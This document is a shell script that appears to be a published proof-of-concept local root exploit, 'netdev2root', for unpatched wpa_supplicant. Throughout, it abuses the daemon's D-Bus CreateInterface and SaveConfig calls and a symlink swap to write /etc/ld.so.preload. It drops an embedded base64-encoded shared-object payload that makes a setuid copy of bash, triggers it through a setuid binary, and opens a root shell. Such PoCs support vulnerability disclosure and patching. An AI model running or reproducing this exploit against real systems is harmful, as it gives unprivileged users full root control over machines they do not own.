#!/bin/sh
#
# netdev2root
# PoC by Siddharth Dushantha (GH @sdushantha | X @sidheart)
#
# Unpatched wpa_supplicant only (no -x<prefix>).

IFACE=${1:-${IFACE:-$(ip -o -4 route show default 2>/dev/null | awk '{print $5; exit}')}}
IFACE=${IFACE:-eth0}

SO=/var/tmp/evil.so
RB=/var/tmp/rootbash
S=fi.w1.wpa_supplicant1
G=/fi/w1/wpa_supplicant1

wpas() { busctl --system call "$S" "$@"; }

# -x<prefix> in the running daemon's argv, with our config outside it?
is_patched() {
    pid=$(busctl --system status "$S" 2>/dev/null | sed -n 's/^PID=//p')
    [ -n "$pid" ] && [ -r "/proc/$pid/cmdline" ] || pid=$(pgrep -o wpa_supplicant 2>/dev/null)
    [ -n "$pid" ] && [ -r "/proc/$pid/cmdline" ] || return 1
    pfx=$(tr '\0' '\n' < "/proc/$pid/cmdline" |
          awk '/^-x/{sub(/^-x/,""); print; exit} p=="-x"{print; exit} {p=$0}')
    [ -n "$pfx" ] || return 1
    case "$W/ld.so.preload" in "$pfx"*) return 1 ;; esac
    [ -w "$pfx" ] && return 1
    return 0
}

not_vulnerable() {
    echo "[-] Target is not vulnerable"
    rm -f "$SO" "$RB" 2>/dev/null
    exit 0
}

[ "$(id -u)" -ne 0 ] || { echo "[!] run as the unprivileged netdev user, not root"; exit 1; }

# Already exploited this boot?  Then just use the existing shell.
if [ -u "$RB" ] && [ "$(stat -c %u "$RB" 2>/dev/null)" = 0 ]; then
    echo "[+] reusing existing setuid shell: $RB"
    exec "$RB" -p
fi

id -nG | tr ' ' '\n' | grep -qx netdev || { echo "[!] user is not in the netdev group"; exit 1; }

W=$(mktemp -d "$HOME/.netdev2root.XXXXXX") || { echo "[-] mktemp failed"; exit 1; }
trap 'rm -rf "$W" "$W.real"' EXIT

# Patched daemon (-x) with an unwritable prefix: nothing to exploit.
if is_patched; then
    not_vulnerable
fi

# A stale root-owned file in sticky /var/tmp cannot be overwritten by us.
rm -f "$SO" "$RB" 2>/dev/null || {
    echo "[-] stale root-owned file in /var/tmp; remove it as root or reboot"
    exit 1
}

# The .so is x86-64 and libc-free.  As root it does:
#   unlink("/etc/ld.so.preload");
#   chown("/var/tmp/rootbash", 0, 0);
#   chmod("/var/tmp/rootbash", 04755);
PAYLOAD='H4sICEOCEmsCA2V2aWwuc28A7ZpBaxNREMdnN03dtmB6ERQV4qFQEN5WodBLJSCtOXgRDxYpNK/d1QSbbNl9FXPy5CGHfp+cStHv4E08efSooIfGt9mZ9O1gsBaFHuYHm//O7P73vZ23Ob15u/F40/c8ICrwAM4igAbqyR03twaB/V2A+fG9MzCdLb+ssFhI7qs6MdeHUFbXNx6vjnmmy1BW1zebzwPv21opa+CVlXw++lroa62UdVIs8mM4g8cyzYsph3xPv5joIr4n1jcL5ydwpu05r/G3TOrH6i0IgiAIgiAIgiBcLu6Nhq+sNAenzcHPWrU5eN98d3J4d/gsTx6tf6rl1z7WqsPtIvHZJmz03EbHX+fy8w9SREEQBEEQBEEQBEG45ISx2Qv3I5Ul6iCN9xMdQfhap6HpHoRpkphdnbUv9GDcB76BIe0T38SY9ou/nY6S8Qn2B1Qxv4Yx7WnXMZ7HmParF1Cvo15Bbfjlcej6HIt/jIrxvf9VYJW1M5MavQvqZe9QtfN6qqjfy/rdQk0KylZe5wEoE78xNk4ibTSouL3zItXdGFSn1zE7Ok11f+zS3c7eP5leXr/vtgbUnkHrQHqLpQPmv4bP8Nk6kVKdK1hjvh638ZrP1p2UrwuPl6Dos/DZujfY+Hz+lA/hrDfE/W55H8q08Vcxd58S9bIuTfGTruM3S/M7b78H8cgeV7GG7v+M+lyCKf5Jvwm+O/kn/S318kQrzLfoXK78Zp4t7Bfa/kP9fgFZsAVOgCQAAA=='

printf 'netdev2root PoC // Siddharth Dushantha (GH @sdushantha | X @sidheart)\n\n'
echo "[*] interface: $IFACE"
echo "[*] dropping payload"
printf '%s' "$PAYLOAD" | base64 -d | gzip -dc > "$SO" || exit 1
chmod 755 "$SO"
cp /bin/bash "$RB" || exit 1

echo "[*] writing config"
printf 'pcsc_reader=x %s\nupdate_config=1\n' "$SO" > "$W/ld.so.preload" || exit 1

obj=$(wpas "$G" "$S" CreateInterface 'a{sv}' 3 \
        Ifname s "$IFACE" Driver s wired ConfigFile s "$W/ld.so.preload" |
      sed -n 's/^o "\(.*\)"$/\1/p')
if [ -z "$obj" ]; then
    if is_patched; then not_vulnerable; fi
    echo "[-] CreateInterface failed (try another IFACE)"
    rm -f "$SO" "$RB" 2>/dev/null
    exit 1
fi

echo "[+] interface created: $obj"
echo "[*] swapping the config dir for /etc and saving"

mv "$W" "$W.real" && ln -s /etc "$W" || exit 1
wpas "$obj" "$S.Interface" SaveConfig
[ -f /etc/ld.so.preload ] || { echo "[-] SaveConfig failed"; exit 1; }

echo "[+] /etc/ld.so.preload written"
echo "[*] triggering ld.so with a setuid binary"
sudo -n true 2>/dev/null || /bin/su --help >/dev/null 2>&1 || true

rm "$W" 2>/dev/null
mv "$W.real" "$W" 2>/dev/null
wpas "$G" "$S" RemoveInterface o "$obj" >/dev/null 2>&1

if [ ! -u "$RB" ]; then
    echo "[-] trigger failed; remove /etc/ld.so.preload as root, then rerun"
    exit 1
fi

rm -rf "$W"
trap - EXIT
exec "$RB" -p
